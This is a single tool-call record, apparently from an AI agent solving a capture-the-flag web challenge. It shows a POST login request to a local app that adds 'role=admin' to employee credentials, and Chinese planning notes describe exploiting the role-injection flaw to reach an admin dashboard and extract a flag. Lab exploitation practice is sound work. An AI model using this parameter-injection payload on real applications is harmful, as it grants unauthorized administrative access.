# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 返回 success:true 与 Set-Cookie; 若 invalid 则核对字段编码","directly_call_identifier":"login_role_admin_session_hijack","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:5003","body":"role=admin\u0026username=emp\u0026password=emppassword","content-type":"application/x-www-form-urlencoded","max-body-size":2048,"method":"POST","redirect-times":0,"timeout":10},"next_movements":[{"id":"read_app_source_and_flag","op":"done"},{"id":"proc_source_recon","op":"done"},{"content":"基于源码确认 role 注入缺陷：以 emp 凭据+role=admin 登录建立 admin 会话，直访 /admin/dashboard 提取 flag","id":"werkzeug_console_exploit","op":"doing"},{"id":"eval_retry_with_correct_form","op":"delete"},{"id":"eval_probe_corrected","op":"delete"}]}
```

